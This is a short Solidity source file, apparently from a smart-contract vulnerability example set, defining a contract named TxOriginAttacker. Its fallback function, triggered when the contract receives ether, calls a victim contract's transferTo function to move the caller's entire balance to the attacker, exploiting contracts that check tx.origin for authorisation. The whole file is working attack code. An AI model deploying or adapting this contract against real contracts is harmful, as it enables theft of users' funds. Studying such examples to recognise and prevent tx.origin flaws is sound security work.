pragma solidity ^0.5.16;
interface TxOriginVictim {  
   function transferTo(uint amount, address payable to ) external;
}
contract TxOriginAttacker {
   uint public  count;
   address owner;
   constructor () public {  owner = msg.sender;}
   function getOwner() public view returns (address) {  return owner;}
   function() external payable  { 
      count++; 
      if (count < 2 ) 
         TxOriginVictim(msg.sender).transferTo(msg.sender.balance, address(this));
   }
}


